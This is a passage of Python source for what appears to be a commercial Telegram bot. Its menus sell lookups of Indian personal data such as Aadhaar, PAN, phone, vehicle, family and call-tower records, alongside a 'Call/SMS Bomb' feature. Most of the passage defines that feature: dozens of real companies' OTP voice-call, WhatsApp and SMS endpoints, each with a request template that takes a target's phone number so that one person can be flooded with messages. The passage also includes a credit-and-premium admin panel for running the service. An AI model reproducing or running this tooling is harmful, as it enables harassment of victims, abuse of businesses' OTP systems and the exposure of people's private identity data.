        ["📱 Phone Lookup", "⚡ Hi-Tek Lookup"],
        ["🆔 Aadhaar Info", "🔄 Aadhar To Pan"],
        ["💳 PAN Card Info", "🧾 PAN to GST"],
        ["🏦 IFSC Lookup", "💸 UPI Info"],
        ["🏢 GST Info", "📡 Call Tower"],
        ["🚗 Vehicle Info", "📄 RC to PDF"],
        ["📸 Instagram Info", "✈️ Telegram OSINT"],
        ["🌍 IP Info", "👨‍👩‍👧 Family Info"],
        ["🇵🇰 Pak Number", "📮 Pincode Info"],
        # ── Dedicated full-width action button ──
        ["💣 Call/SMS Bomb"],
    ]
    names = list(load_custom_buttons().keys())
    for i in range(0, len(names), 2):
        row = [names[i]]
        if i+1 < len(names): row.append(names[i+1])
        buttons.append(row)
    lnames = list(load_link_buttons().keys())
    for i in range(0, len(lnames), 2):
        row = [lnames[i]]
        if i+1 < len(lnames): row.append(lnames[i+1])
        buttons.append(row)
    buttons.append(["🔗 Refer & Earn", "🎟️ Redeem Code"])
    buttons.append(["👤 My Account", "ℹ️ Help & Guide"])
    buttons.append(["👑 Contact Owner"])
    if is_admin(user_id):
        buttons.append(["🛠️ Admin Panel"])
    return [[b for b in row if b not in hidden] for row in buttons if [b for b in row if b not in hidden]]

def get_user_keyboard(user_id): return ReplyKeyboardMarkup(build_main_buttons(user_id), resize_keyboard=True, input_field_placeholder="Choose a module...")
def get_stop_keyboard(): return ReplyKeyboardMarkup([["🛑 Stop Bomb"]], resize_keyboard=True)
def get_keyboard(user_id): return get_user_keyboard(user_id)

BUTTON_LOOKUP_MAP = {
    "📱 Phone Lookup": "phone",
    "⚡ Hi-Tek Lookup": "hi_tek",
    "🔍 Osint Search": "vehicle2",
    "📡 Call Tower": "tower",
    "🆔 Aadhaar Info": "aadhar",
    "🔄 Aadhar To Pan": "aadhar_to_pan",
    "💳 PAN Card Info": "pan",
    "🏦 IFSC Lookup": "ifsc",
    "💸 UPI Info": "upi",
    "🏢 GST Info": "gst",
    "🧾 PAN to GST": "pan_to_gst",
    "🚗 Vehicle Info": "vehicle",
    "📄 RC to PDF": "rc_pdf",
    "📸 Instagram Info": "instagram",
    "✈️ Telegram OSINT": "tg",
    "🌍 IP Info": "ip",
    "👨‍👩‍👧 Family Info": "family",
    "🇵🇰 Pak Number": "pak",
    "📮 Pincode Info": "pincode",
}
BUTTON_LOOKUP_ALIASES = {
    # Legacy cached keyboard compatibility
    "🔎 Advanced OSINT": "vehicle2",
    "Osint Search": "vehicle2",
    "📱 Hi Tek": "hi_tek",
    "🆔 Aadhar": "aadhar",
    "🪪 Aadhar To Name": "aadhar_to_pan",
    "Aadhar To Name": "aadhar_to_pan",
    "Aadhaar To Name": "aadhar_to_pan",
    "aadhar to name": "aadhar_to_pan",
    "🔄 Aadhaar To Pan": "aadhar_to_pan",
    "Aadhar To Pan": "aadhar_to_pan",
    "Aadhaar To Pan": "aadhar_to_pan",
    "aadhar to pan": "aadhar_to_pan",
    "💳 PAN Lookup": "pan",
    "🚗 Vehicle Lookup": "vehicle",
    "Advanced Osint Search": "vehicle2",
    "🔍 Advanced Osint Search": "vehicle2",
    "🚗 Vehicle2 Lookup": "vehicle2",
    "Vehicle2 Lookup": "vehicle2",
    "🚗 Advanced Osint Search": "vehicle2",
    "🔍🌍Leak Data Search": "vehicle2",
    "💳 UPI Lookup": "upi",
    "🕵️ Telegram ID Lookup": "tg",
    "🌍 IP Lookup": "ip",
    "🇵🇰 Pak Lookup": "pak",
    "👨‍👩‍👧 Family Lookup": "family",
    "📸 Instagram Lookup": "instagram",
    "🏢 GST Lookup": "gst",
    "📄 PAN to GST": "pan_to_gst",
    "PAN to GST": "pan_to_gst",
    "PAN To GST": "pan_to_gst",
    "pan to gst": "pan_to_gst",
    "📡 Call Tower Lookup": "tower",
    "📮 Pincode Lookup": "pincode",
    "Pincode Info": "pincode",
    "pincode info": "pincode",
    "pincode": "pincode",
}
LOOKUP_TO_DISPLAY = {v: k for k, v in BUTTON_LOOKUP_MAP.items()}

ALL_MAIN_BUTTON_TEXTS = set(BUTTON_LOOKUP_MAP.keys()) | set(BUTTON_LOOKUP_ALIASES.keys()) | {
    "💣 Call/SMS Bomb", "🛑 Stop Bomb",
    "🔗 Refer & Earn", "🎟️ Redeem Code",
    "👤 My Account", "ℹ️ Help & Guide", "👑 Contact Owner", "🛠️ Admin Panel",
    # Legacy utility buttons
    "👤 Owner", "ℹ️ Bot Help", "🛠️ Bot Management",
}

def _norm_btn_text(text):
    if not text:
        return ""
    s = str(text)
    s = re.sub(r'[\u200b\u200c\u200d\ufeff\ufe0e\ufe0f]', '', s)
    s = re.sub(r'\s+', ' ', s).strip().lower()
    return s

def _btn_label_only(text):
    s = _norm_btn_text(text)
    # Strip leading emojis/symbols so variant emojis still match cleanly
    s = re.sub(r'^[^a-z0-9]+', '', s).strip()
    return s

_NORM_LOOKUP_MAP = {}
_LABEL_LOOKUP_MAP = {}
for _k, _v in list(BUTTON_LOOKUP_MAP.items()) + list(BUTTON_LOOKUP_ALIASES.items()):
    _nk = _norm_btn_text(_k)
    if _nk and _nk not in _NORM_LOOKUP_MAP:
        _NORM_LOOKUP_MAP[_nk] = _v
    _lk = _btn_label_only(_k)
    if _lk and _lk not in _LABEL_LOOKUP_MAP:
        _LABEL_LOOKUP_MAP[_lk] = _v

_UTILITY_BUTTON_LABELS = {
    "refer & earn": "refer",
    "refer and earn": "refer",
    "redeem code": "redeem",
    "contact owner": "owner",
    "owner": "owner",
    "help & guide": "help",
    "bot help": "help",
    "help": "help",
    "my account": "account",
    "account": "account",
    "admin panel": "admin",
    "bot management": "admin",
    "call/sms bomb": "bomb",
    "stop bomb": "stop_bomb",
}

def resolve_lookup_button(text):
    if not text:
        return None
    if text in BUTTON_LOOKUP_MAP:
        return BUTTON_LOOKUP_MAP[text]
    if text in BUTTON_LOOKUP_ALIASES:
        return BUTTON_LOOKUP_ALIASES[text]
    nt = _norm_btn_text(text)
    if nt in _NORM_LOOKUP_MAP:
        return _NORM_LOOKUP_MAP[nt]
    lt = _btn_label_only(text)
    if lt in _LABEL_LOOKUP_MAP:
        return _LABEL_LOOKUP_MAP[lt]
    return None

def resolve_utility_button(text):
    if not text:
        return None
    lt = _btn_label_only(text)
    return _UTILITY_BUTTON_LABELS.get(lt)

def resolve_dict_button(text, mapping):
    if not text or not mapping:
        return None
    if text in mapping:
        return text
    nt = _norm_btn_text(text)
    lt = _btn_label_only(text)
    for k in mapping.keys():
        if _norm_btn_text(k) == nt:
            return k
    if lt:
        for k in mapping.keys():
            if _btn_label_only(k) == lt:
                return k
    return None

def is_menu_button(text):
    if not text: return False
    t = text.strip()
    if t.startswith("/"): return True
    if t.lower() in ("cancel", "/cancel"): return True
    if resolve_lookup_button(t) or resolve_utility_button(t): return True
    if resolve_dict_button(t, load_custom_buttons()): return True
    if resolve_dict_button(t, load_link_buttons()): return True
    return False

def clear_user_pending_actions(context):
    keys = [
        "admin_action", "credit_targets", "credit_remove_targets", "approve_duration", "block_targets",
        "notes_target", "lookup_type", "bomb_mode", "awaiting_redeem",
        "pay_new_name", "pay_new_value", "pay_new_emoji", "pay_new_note",
        "plan_label", "plan_price", "redeem_credits", "replace_api_target",
        "set_prompt_target", "hide_field_target", "addword_target",
        "setword_target", "setword_spec_target", "setword_spec_value_input",
        "json_add_target", "json_add_key_input", "protect_target",
        "promote_perm", "new_link_name", "new_link_url", "new_link_btn_text",
        "new_button_name", "new_button_api"
    ]
    for k in keys:
        context.user_data.pop(k, None)
    clear_active_lookup(context)

def get_bot_management_menu():
    dm_s = "ON" if load_dm_mode().get("enabled", True) else "OFF"
    mt_s = "ON" if load_maintenance().get("enabled") else "OFF"
    gm_s = "🟢" if load_global_mode().get("everyone_approved") else "⚪"
    pv = load_payment_verify(); av_s = "✅" if pv.get("auto_verify_enabled", True) else "🚫"
    pp_count = len(load_premium_pending())
    pp_badge = f" ({pp_count})" if pp_count > 0 else ""
    cfg = load_config()
    dc = cfg.get("default_credits", 5)
    rc = cfg.get("referral_credits", 3)
    pb_s = "ON" if cfg.get("powered_by_enabled", True) else "OFF"
    redeem_count = len(load_redeem_codes())
    kb = [
        [InlineKeyboardButton("━━ 📊 ANALYTICS & LOGS ━━", callback_data="admin_noop")],
        [InlineKeyboardButton("📊 Bot Stats", callback_data="admin_stats"),
         InlineKeyboardButton("📈 Usage Stats", callback_data="admin_usage")],
        [InlineKeyboardButton("👥 All Users", callback_data="admin_all_users"),
         InlineKeyboardButton("⏰ Recent Active", callback_data="admin_recent")],
        [InlineKeyboardButton("🔍 View Logs", callback_data="admin_query_view"),
         InlineKeyboardButton("⬇️ Export Logs", callback_data="admin_query_scope")],
        [InlineKeyboardButton("🔎 Find User", callback_data="admin_find_user"),
         InlineKeyboardButton("🏘️ Groups", callback_data="admin_group_track")],

        [InlineKeyboardButton("━━ 💰 CREDITS & REWARDS ━━", callback_data="admin_noop")],
        [InlineKeyboardButton(f"🎁 Signup: {dc}", callback_data="admin_set_default_credits"),
         InlineKeyboardButton(f"🔗 Referral: {rc}", callback_data="admin_set_referral_credits")],
        [InlineKeyboardButton("➕ Add Credits", callback_data="admin_addcredits"),
         InlineKeyboardButton("➖ Deduct Credits", callback_data="admin_removecredits")],
        [InlineKeyboardButton("💰 Credit ALL", callback_data="admin_credit_all"),
         InlineKeyboardButton("🔄 Reset Global", callback_data="admin_reset_global_credit")],
        [InlineKeyboardButton("📋 Credits List", callback_data="admin_credits_list"),
         InlineKeyboardButton("🏆 Top Referrers", callback_data="admin_top_referrers")],
        [InlineKeyboardButton(f"🎟️ Redeem Codes ({redeem_count})", callback_data="admin_redeem_menu")],

        [InlineKeyboardButton("━━ ⭐ PREMIUM & PAYMENTS ━━", callback_data="admin_noop")],
        [InlineKeyboardButton(f"⭐ Pending{pp_badge}", callback_data="admin_premium_pending"),
         InlineKeyboardButton("👑 Premium Users", callback_data="admin_premium_users_list")],
        [InlineKeyboardButton("💎 Plans", callback_data="admin_premium_plans"),
         InlineKeyboardButton("💳 Payments", callback_data="admin_payment_menu")],
        [InlineKeyboardButton(f"🤖 Auto-Verify {av_s}", callback_data="admin_autoverify"),
         InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast")],

        [InlineKeyboardButton("━━ 👥 USER MANAGEMENT ━━", callback_data="admin_noop")],
        [InlineKeyboardButton("⏰ Approve (Time)", callback_data="admin_approve_duration"),
         InlineKeyboardButton("✅ Approve (Bulk)", callback_data="admin_approve_menu")],
        [InlineKeyboardButton(f"✅ Approve All {gm_s}", callback_data="admin_approve_all"),
         InlineKeyboardButton("❌ Unapprove", callback_data="admin_unapprove_menu")],
        [InlineKeyboardButton("📋 Approved", callback_data="admin_list_approved"),
         InlineKeyboardButton("⏳ Pending", callback_data="admin_list_pending")],
        [InlineKeyboardButton("🚫 Block User", callback_data="admin_block"),
         InlineKeyboardButton("✅ Unblock User", callback_data="admin_unblock")],
        [InlineKeyboardButton("📋 Blocked", callback_data="admin_list_blocked"),
         InlineKeyboardButton("❌ Unapprove All", callback_data="admin_unapprove_all")],
        [InlineKeyboardButton("👤 User Details", callback_data="admin_user_details"),
         InlineKeyboardButton("📝 User Notes", callback_data="admin_user_notes")],
        [InlineKeyboardButton("👑 Promote", callback_data="admin_promote"),
         InlineKeyboardButton("🚫 Demote", callback_data="admin_demote")],
        [InlineKeyboardButton("📋 List Admins", callback_data="admin_list_admins")],

        [InlineKeyboardButton("━━ 🎛️ APIS & BUTTONS ━━", callback_data="admin_noop")],
        [InlineKeyboardButton("🔄 Replace API", callback_data="admin_replace_api"),
         InlineKeyboardButton("↩️ Undo API", callback_data="admin_undo_api")],
        [InlineKeyboardButton("📋 API Overrides", callback_data="admin_list_api_overrides"),
         InlineKeyboardButton("⚙️ Prefix Modes", callback_data="admin_prefix_modes")],
        [InlineKeyboardButton("➕ Add Button", callback_data="admin_add_button"),
         InlineKeyboardButton("🗑️ Delete Button", callback_data="admin_delete_button")],
        [InlineKeyboardButton("📋 List Buttons", callback_data="admin_list_buttons"),
         InlineKeyboardButton("✏️ Set Prompt", callback_data="admin_set_prompt")],
        [InlineKeyboardButton("➕ Add Link", callback_data="admin_add_link"),
         InlineKeyboardButton("🗑️ Del Link", callback_data="admin_del_link")],
        [InlineKeyboardButton("📋 List Links", callback_data="admin_list_links"),
         InlineKeyboardButton("💣 Bomb APIs", callback_data="admin_bomb_menu")],

        [InlineKeyboardButton("━━ 📝 OUTPUT & BRANDING ━━", callback_data="admin_noop")],
        [InlineKeyboardButton("🙈 Hide Field", callback_data="admin_hide_field"),
         InlineKeyboardButton("👁️ Unhide Field", callback_data="admin_unhide_field")],
        [InlineKeyboardButton("📋 Hidden List", callback_data="admin_list_hidden"),
         InlineKeyboardButton(f"✨ Powered-By: {pb_s}", callback_data="admin_toggle_poweredby")],
        [InlineKeyboardButton("✏️ Edit Powered-By", callback_data="admin_edit_poweredby"),
         InlineKeyboardButton("📝 Add Word (All)", callback_data="admin_addword_global")],
        [InlineKeyboardButton("📝 Add Word (Btn)", callback_data="admin_addword_button"),
         InlineKeyboardButton("🗑️ Del Add Word", callback_data="admin_remove_addword")],
        [InlineKeyboardButton("📋 Add Words", callback_data="admin_list_addwords"),
         InlineKeyboardButton("🎯 Set Response", callback_data="admin_setword")],
        [InlineKeyboardButton("🎯 Specific Word", callback_data="admin_setword_specific"),
         InlineKeyboardButton("🗑️ Del Set Word", callback_data="admin_remove_setword")],
        [InlineKeyboardButton("➕ JSON Add", callback_data="admin_json_add"),
         InlineKeyboardButton("🗑️ JSON Remove", callback_data="admin_json_remove")],
        [InlineKeyboardButton("📋 JSON List", callback_data="admin_json_list"),
         InlineKeyboardButton("🛡️ Protect Value", callback_data="admin_protect_value")],
        [InlineKeyboardButton("🔓 Unprotect", callback_data="admin_unprotect_value"),
         InlineKeyboardButton("📋 Protected", callback_data="admin_list_protected")],

        [InlineKeyboardButton("━━ 🔐 ACCESS & SYSTEM ━━", callback_data="admin_noop")],
        [InlineKeyboardButton("👥 Group Only", callback_data="admin_group_only"),
         InlineKeyboardButton("📋 Group-Only List", callback_data="admin_list_grouponly")],
        [InlineKeyboardButton("📢 Add ForceJoin", callback_data="admin_add_forcejoin"),
         InlineKeyboardButton("🗑️ Del ForceJoin", callback_data="admin_remove_forcejoin")],
        [InlineKeyboardButton("📋 ForceJoins", callback_data="admin_list_forcejoins"),
         InlineKeyboardButton(f"📩 DM Mode: {dm_s}", callback_data="admin_toggle_dm")],
        [InlineKeyboardButton("🔓 Grant DM", callback_data="admin_grant_dm"),
         InlineKeyboardButton("🔒 Revoke DM", callback_data="admin_revoke_dm")],
        [InlineKeyboardButton("📋 DM List", callback_data="admin_dm_list"),
         InlineKeyboardButton(f"🔧 Maint: {mt_s}", callback_data="admin_toggle_maintenance")],
        [InlineKeyboardButton("👑 Owner Settings", callback_data="admin_set_owner_username"),
         InlineKeyboardButton("👋 Welcome Msg", callback_data="admin_set_welcome")],
        [InlineKeyboardButton("💾 Backup Zip", callback_data="admin_backup"),
         InlineKeyboardButton("🗑️ Clear Logs", callback_data="admin_clear_logs")],
        [InlineKeyboardButton("❌ Close Panel", callback_data="admin_close")],
    ]
    return InlineKeyboardMarkup(kb)

def get_admin_panel_header():
    cfg = load_config()
    users = len(load_all_users())
    approved = len(load_approved())
    pending = len(load_premium_pending())
    tc = sum(u.get("bomb_credits", 0) for u in load_data().values())
    dm_s = "ON" if load_dm_mode().get("enabled", True) else "OFF"
    mt_s = "ON" if load_maintenance().get("enabled") else "OFF"
    gm_s = "ON" if load_global_mode().get("everyone_approved") else "OFF"
    return (
        "🛠️ *ADMIN CONTROL PANEL*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 Users: `{users}`  •  ✅ Approved: `{approved}`  •  ⭐ Pending: `{pending}`\n"
        f"💳 Credits: `{tc}`  •  🌍 Global: `{gm_s}`\n"
        f"📩 DM: `{dm_s}`  •  🔧 Maint: `{mt_s}`\n"
        f"👑 Owner: @{cfg.get('owner_username', 'Skyler7565').lstrip('@')}\n"
        "━━━━━━━━━━━━━━━━━━━━"
    )

def get_back_keyboard(): return InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back to Panel", callback_data="admin_back")]])

def button_selector_keyboard(prefix, include_global=True):
    items = list(BUTTON_LOOKUP_MAP.items())
    kb = []
    for i in range(0, len(items), 2):
        row = [InlineKeyboardButton(items[i][0], callback_data=f"{prefix}:{items[i][1]}")]
        if i + 1 < len(items):
            row.append(InlineKeyboardButton(items[i+1][0], callback_data=f"{prefix}:{items[i+1][1]}"))
        kb.append(row)
    cnames = list(load_custom_buttons().keys())
    for i in range(0, len(cnames), 2):
        row = [InlineKeyboardButton(f"⚙️ {cnames[i]}", callback_data=f"{prefix}:custom_{cnames[i]}")]
        if i + 1 < len(cnames):
            row.append(InlineKeyboardButton(f"⚙️ {cnames[i+1]}", callback_data=f"{prefix}:custom_{cnames[i+1]}"))
        kb.append(row)
    if include_global:
        kb.append([InlineKeyboardButton("🌍 GLOBAL (All Buttons)", callback_data=f"{prefix}:__global__")])
    kb.append([InlineKeyboardButton("🔙 Back to Panel", callback_data="admin_back")])
    return InlineKeyboardMarkup(kb)

#==================== BOMB APIS ====================#
CALL_APIS = [
    {"name":"Tata Capital Voice Call","url":"https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}","isOtpViaCallAtLogin":"true"}}'},
    {"name":"1MG Voice Call","url":"https://www.1mg.com/auth_api/v6/create_token","method":"POST","headers":{"Content-Type":"application/json; charset=utf-8"},"data":lambda p:f'{{"number":"{p}","otp_on_call":true}}'},
    {"name":"Swiggy Call Verification","url":"https://profile.swiggy.com/api/v3/app/request_call_verification","method":"POST","headers":{"Content-Type":"application/json; charset=utf-8"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"Myntra Voice Call","url":"https://www.myntra.com/gw/mobile-auth/voice-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"Flipkart Voice Call","url":"https://www.flipkart.com/api/6/user/voice-otp/generate","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"Amazon Voice Call","url":"https://www.amazon.in/ap/signin","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded"},"data":lambda p:f"phone={p}&action=voice_otp"},
    {"name":"Paytm Voice Call","url":"https://accounts.paytm.com/signin/voice-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}"}}'},
    {"name":"Zomato Voice Call","url":"https://www.zomato.com/php/o2_api_handler.php","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded"},"data":lambda p:f"phone={p}&type=voice"},
    {"name":"MakeMyTrip Voice Call","url":"https://www.makemytrip.com/api/4/voice-otp/generate","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}"}}'},
    {"name":"Goibibo Voice Call","url":"https://www.goibibo.com/user/voice-otp/generate/","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}"}}'},
    {"name":"Ola Voice Call","url":"https://api.olacabs.com/v1/voice-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}"}}'},
    {"name":"Uber Voice Call","url":"https://auth.uber.com/v2/voice-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}"}}'},
]
WHATSAPP_APIS = [
    {"name":"KPN WhatsApp","url":"https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6","method":"POST","headers":{"x-app-id":"66ef3594-1e51-4e15-87c5-05fc8208a20f","content-type":"application/json; charset=UTF-8"},"data":lambda p:f'{{"notification_channel":"WHATSAPP","phone_number":{{"country_code":"+91","number":"{p}"}}}}'},
    {"name":"Foxy WhatsApp","url":"https://www.foxy.in/api/v2/users/send_otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"user":{{"phone_number":"+91{p}"}},"via":"whatsapp"}}'},
    {"name":"Stratzy WhatsApp","url":"https://stratzy.in/api/web/whatsapp/sendOTP","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phoneNo":"{p}"}}'},
    {"name":"Jockey WhatsApp","url":lambda p:f"https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{p}?whatsapp=true","method":"GET","headers":{},"data":None},
    {"name":"Rappi WhatsApp","url":"https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create","method":"POST","headers":{"Content-Type":"application/json; charset=utf-8"},"data":lambda p:f'{{"country_code":"+91","phone":"{p}"}}'},
    {"name":"Eka Care WhatsApp","url":"https://auth.eka.care/auth/init","method":"POST","headers":{"Content-Type":"application/json; charset=UTF-8"},"data":lambda p:f'{{"payload":{{"allowWhatsapp":true,"mobile":"+91{p}"}},"type":"mobile"}}'},
]
SMS_APIS = [
    {"name":"Lenskart SMS","url":"https://api-gateway.juno.lenskart.com/v3/customers/sendOtp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phoneCode":"+91","telephone":"{p}"}}'},
    {"name":"NoBroker SMS","url":"https://www.nobroker.in/api/v3/account/otp/send","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded"},"data":lambda p:f"phone={p}&countryCode=IN"},
    {"name":"PharmEasy SMS","url":"https://pharmeasy.in/api/v2/auth/send-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}"}}'},
    {"name":"Wakefit SMS","url":"https://api.wakefit.co/api/consumer-sms-otp/","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"Hungama OTP","url":"https://communication.api.hungama.com/v1/communication/otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobileNo":"{p}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}}'},
    {"name":"Meru Cab","url":"https://merucabapp.com/api/otp/generate","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded"},"data":lambda p:f"mobile_number={p}"},
    {"name":"Doubtnut","url":"https://api.doubtnut.com/v4/student/login","method":"POST","headers":{"content-type":"application/json; charset=utf-8"},"data":lambda p:f'{{"phone_number":"{p}","language":"en"}}'},
    {"name":"PenPencil","url":"https://api.penpencil.co/v1/users/resend-otp?smsType=1","method":"POST","headers":{"content-type":"application/json; charset=utf-8"},"data":lambda p:f'{{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{p}"}}'},
    {"name":"Snitch","url":"https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile_number":"+91{p}"}}'},
    {"name":"Dayco India","url":"https://ekyc.daycoindia.com/api/nscript_functions.php","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8"},"data":lambda p:f"api=send_otp&brand=dayco&mob={p}&resend_otp=resend_otp"},
    {"name":"BeepKart","url":"https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}","city":362}}'},
    {"name":"Lending Plate","url":"https://lendingplate.com/api.php","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8"},"data":lambda p:f"mobiles={p}&resend=Resend"},
    {"name":"ShipRocket","url":"https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobileNumber":"{p}"}}'},
    {"name":"GoKwik","url":"https://gkx.gokwik.co/v3/gkstrict/auth/otp/send","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}","country":"in"}}'},
    {"name":"NewMe","url":"https://prodapi.newme.asia/web/otp/request","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile_number":"{p}","resend_otp_request":true}}'},
    {"name":"Univest","url":lambda p:f"https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={p}","method":"GET","headers":{},"data":None},
    {"name":"Smytten","url":"https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}","email":"test@example.com"}}'},
    {"name":"BikeFixup","url":"https://api.bikefixup.com/api/v2/send-registration-otp","method":"POST","headers":{"Content-Type":"application/json; charset=UTF-8"},"data":lambda p:f'{{"phone":"{p}","app_signature":"4pFtQJwcz6y"}}'},
    {"name":"WellAcademy","url":"https://wellacademy.in/store/api/numberLoginV2","method":"POST","headers":{"Content-Type":"application/json; charset=UTF-8"},"data":lambda p:f'{{"contact_no":"{p}"}}'},
    {"name":"ServeTel","url":"https://api.servetel.in/v1/auth/otp","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded; charset=utf-8"},"data":lambda p:f"mobile_number={p}"},
    {"name":"GoPink Cabs","url":"https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8"},"data":lambda p:f"check_mobile_number=1&contact={p}"},
    {"name":"Shemaroome","url":"https://www.shemaroome.com/users/resend_otp","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8"},"data":lambda p:f"mobile_no=%2B91{p}"},
    {"name":"Cossouq","url":"https://www.cossouq.com/mobilelogin/otp/send","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded"},"data":lambda p:f"mobilenumber={p}&otptype=register"},
    {"name":"MyImagineStore","url":"https://www.myimaginestore.com/mobilelogin/index/registrationotpsend/","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8"},"data":lambda p:f"mobile={p}"},
    {"name":"Otpless","url":"https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","selectedCountryCode":"+91"}}'},
    {"name":"MyHubble Money","url":"https://api.myhubble.money/v1/auth/otp/generate","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phoneNumber":"{p}","channel":"SMS"}}'},
    {"name":"Tata Capital Business","url":"https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobileNumber":"{p}","deviceOs":"Android","sourceName":"MitayeFaasleWebsite"}}'},
    {"name":"DealShare","url":"https://services.dealshare.in/userservice/api/v1/user-login/send-login-code","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","hashCode":"k387IsBaTmn"}}'},
    {"name":"Snapmint","url":"https://api.snapmint.com/v1/public/sign_up","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}"}}'},
    {"name":"Housing.com","url":"https://login.housing.com/api/v2/send-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}","country_url_name":"in"}}'},
    {"name":"RentoMojo","url":"https://www.rentomojo.com/api/RMUsers/isNumberRegistered","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}"}}'},
    {"name":"Khatabook","url":"https://api.khatabook.com/v1/auth/request-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}","app_signature":"wk+avHrHZf2"}}'},
    {"name":"Netmeds","url":"https://apiv2.netmeds.com/mst/rest/v1/id/details/","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"Nykaa","url":"https://www.nykaa.com/app-api/index.php/customer/send_otp","method":"POST","headers":{"Content-Type":"application/x-www-form-urlencoded"},"data":lambda p:f"source=sms&app_version=3.0.9&mobile_number={p}&platform=ANDROID&domain=nykaa"},
    {"name":"RummyCircle","url":"https://www.rummycircle.com/api/fl/auth/v3/getOtp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","isPlaycircle":false}}'},
    {"name":"Animall","url":"https://animall.in/zap/auth/login","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}","signupPlatform":"NATIVE_ANDROID"}}'},
    {"name":"Entri","url":"https://entri.app/api/v3/users/check-phone/","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}"}}'},
    {"name":"Cosmofeed","url":"https://prod.api.cosmofeed.com/api/user/authenticate","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}","version":"1.4.28"}}'},
    {"name":"Aakash","url":"https://antheapi.aakash.ac.in/api/generate-lead-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile_number":"{p}","activity_type":"aakash-myadmission"}}'},
    {"name":"Revv","url":"https://st-core-admin.revv.co.in/stCore/api/customer/v1/init","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","deviceType":"website"}}'},
    {"name":"DeHaat","url":"https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","client_id":"kisan-app"}}'},
    {"name":"A23 Games","url":"https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","device_id":"android123","model":"Google,Android SDK built for x86,10"}}'},
